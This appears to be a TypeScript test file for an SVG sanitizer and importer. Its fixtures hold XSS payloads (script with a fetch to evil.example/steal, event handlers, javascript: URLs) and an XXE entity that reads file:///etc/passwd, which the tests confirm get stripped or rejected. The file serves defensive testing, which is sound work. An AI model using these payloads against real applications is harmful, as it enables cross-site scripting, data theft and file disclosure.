import test from 'node:test';
import assert from 'node:assert/strict';
import {
  importSvgDocument,
  sanitizeSvgDataUrl,
  sanitizeSvgMarkup,
  validateFontDataUrl,
  validateRasterDataUrl,
} from './svgSecurity';

test('sanitizeSvgMarkup strips scripts, foreignObject, event handlers, SMIL triggers, and external refs', () => {
  const maliciousSvg = `<?xml version="1.0"?>
  <!DOCTYPE svg>
  <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 200" onload="alert('xss')">
    <script>fetch('https://evil.example/steal')</script>
    <foreignObject width="100" height="100"><body xmlns="http://www.w3.org/1999/xhtml"><img src="x" onerror="alert(1)"/></body></foreignObject>
    <iframe src="https://evil.example/frame"/>
    <style>
      @import url('https://evil.example/evil.css');
      .bad { fill: url('https://evil.example/p'); background: expression(alert(1)); }
      .good { fill: #90de4d; stroke: #111111; }
    </style>
    <animate attributeName="href" to="javascript:alert(1)" />
    <a href="javascript:alert(2)">
      <rect class="good" x="10" y="10" width="80" height="80" onclick="alert(3)" />
    </a>
    <image href="https://evil.example/tracker.png" x="0" y="0" width="50" height="50"/>
    <image href="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==" x="100" y="100" width="20" height="20"/>
    <use href="https://evil.example/defs.svg#icon"/>
    <use href="#localShape"/>
  </svg>`;

  const res = sanitizeSvgMarkup(maliciousSvg);
  assert.ok(res.strippedCount > 0, 'Should record stripped malicious constructs');
  assert.doesNotMatch(res.sanitizedSvg, /<script/i);
  assert.doesNotMatch(res.sanitizedSvg, /<foreignObject/i);
  assert.doesNotMatch(res.sanitizedSvg, /<iframe/i);
  assert.doesNotMatch(res.sanitizedSvg, /<animate/i);
  assert.doesNotMatch(res.sanitizedSvg, /onload=/i);
  assert.doesNotMatch(res.sanitizedSvg, /onclick=/i);
  assert.doesNotMatch(res.sanitizedSvg, /onerror=/i);
  assert.doesNotMatch(res.sanitizedSvg, /javascript:/i);
  assert.doesNotMatch(res.sanitizedSvg, /https:\/\/evil\.example/i);
  assert.doesNotMatch(res.sanitizedSvg, /@import/i);
  assert.doesNotMatch(res.sanitizedSvg, /expression\(/i);

  // Preserved safe vector geometry, safe CSS class, local #fragment use, and data:image/png
  assert.match(res.sanitizedSvg, /<rect class="good" x="10" y="10" width="80" height="80"\/>/);
  assert.match(res.sanitizedSvg, /\.good \{ fill:#90de4d;stroke:#111111 \}/);
  assert.match(res.sanitizedSvg, /<use href="#localShape"\/>/);
  assert.match(res.sanitizedSvg, /data:image\/png;base64,/);
});

test('sanitizeSvgMarkup blocks ENTITY declarations and excessive nesting/element counts', () => {
  assert.throws(
    () =>
      sanitizeSvgMarkup(
        '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg><text>&xxe;</text></svg>'
      ),
    /entidad/i
  );

  // Depth limit
  let deep = '<svg xmlns="http://www.w3.org/2000/svg">';
  for (let i = 0; i < 80; i++) deep += '<g>';
  deep += '<rect width="10" height="10"/>';
  for (let i = 0; i < 80; i++) deep += '</g>';
  deep += '</svg>';
  assert.throws(() => sanitizeSvgMarkup(deep), /profundidad/i);
});

test('sanitizeSvgDataUrl sanitizes base64 and utf8 SVG data URLs and rejects unsafe schemes', () => {
  const raw = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><circle cx="20" cy="20" r="10" fill="#90de4d"/><script>alert(1)</script></svg>';
  const b64 = Buffer.from(raw, 'utf-8').toString('base64');
  const sanitized = sanitizeSvgDataUrl(`data:image/svg+xml;base64,${b64}`);
  const decoded = decodeURIComponent(sanitized.replace('data:image/svg+xml;utf8,', ''));
  assert.doesNotMatch(decoded, /onload=/i);
  assert.doesNotMatch(decoded, /<script/i);
  assert.match(decoded, /<circle cx="20" cy="20" r="10" fill="#90de4d"\/>/);

  assert.throws(() => sanitizeSvgDataUrl('https://evil.example/evil.svg'));
  assert.throws(() => sanitizeSvgDataUrl('data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=='));
  assert.equal(validateRasterDataUrl('https://evil.example/a.png'), false);
  assert.equal(validateFontDataUrl('https://evil.example/a.woff2'), false);
});

test('importSvgDocument preserves nested <g> transforms, viewBox offset, CSS <style>, inherited styles, <use>, and <text>', () => {
  const svg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="10 20 200 100" width="400" height="200">
    <defs>
      <style>
        .brand { fill: #90de4d; stroke: #112233; stroke-width: 2; }
      </style>
      <g id="badge">
        <rect x="0" y="0" width="10" height="10" class="brand"/>
      </g>
    </defs>
    <g fill="#ff5500" opacity="0.5" transform="translate(20, 30)">
      <path d="M 0 0 L 10 0 L 10 10 Z" />
      <use href="#badge" x="5" y="5" />
    </g>
    <text x="15" y="45" font-family="Georgia" font-size="18" text-anchor="middle" fill="#ffffff">Hola SVG</text>
  </svg>`;

  const imported = importSvgDocument(svg);
  assert.equal(imported.width, 400);
  assert.equal(imported.height, 200);
  assert.equal(imported.useSvgDataUrlLayer, false);
  assert.equal(imported.vectorObjects.length, 3);

  // viewBox min=(10,20) scaled 2x -> (0,0) in group translate(20,30) becomes svg coord (20,30) -> ((20-10)*2, (30-20)*2) = (20, 20)
  const pathObj = imported.vectorObjects[0];
  assert.equal(pathObj.type, 'path');
  assert.equal(pathObj.fill, '#ff5500');
  assert.equal(pathObj.opacity, 0.5);
  assert.match(pathObj.d || '', /^M 20 20 L 40 20 L 40 40 Z$/);

  // <use href="#badge" x="5" y="5"/> inside translate(20,30) -> origin (25,35) -> ((25-10)*2, (35-20)*2) = (30, 30), size 10*2 = 20
  const useRect = imported.vectorObjects[1];
  assert.equal(useRect.type, 'shape');
  assert.equal(useRect.shapeType, 'rect');
  assert.equal(useRect.fill, '#90de4d');
  assert.equal(useRect.stroke, '#112233');
  assert.equal(useRect.x, 30);
  assert.equal(useRect.y, 30);
  assert.equal(useRect.width, 20);
  assert.equal(useRect.height, 20);

  // <text> with viewBox 2x scaling
  const textObj = imported.vectorObjects[2];
  assert.equal(textObj.type, 'text');
  assert.equal(textObj.text, 'Hola SVG');
  assert.equal(textObj.fontSize, 36);
  assert.equal(textObj.textAlign, 'center');
});

test('importSvgDocument preserves lossless sanitized svgDataUrl when complex defs (gradients/clips/filters) are used', () => {
  const complexSvg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 120" onload="alert(1)">
    <defs>
      <linearGradient id="g1" x1="0%" y1="0%" x2="100%" y2="100%">
        <stop offset="0%" stop-color="#90de4d"/>
        <stop offset="100%" stop-color="#141812"/>
      </linearGradient>
    </defs>
    <rect x="10" y="10" width="100" height="100" rx="16" fill="url(#g1)"/>
    <script>alert('bad')</script>
  </svg>`;

  const imported = importSvgDocument(complexSvg);
  assert.equal(imported.hasComplexFeatures, true);
  assert.equal(imported.useSvgDataUrlLayer, true);
  const decoded = decodeURIComponent(
    imported.sanitizedSvgDataUrl.replace('data:image/svg+xml;utf8,', '')
  );
  assert.match(decoded, /linearGradient id="g1"/);
  assert.match(decoded, /fill="url\(#g1\)"/);
  assert.doesNotMatch(decoded, /onload=/i);
  assert.doesNotMatch(decoded, /<script/i);
});
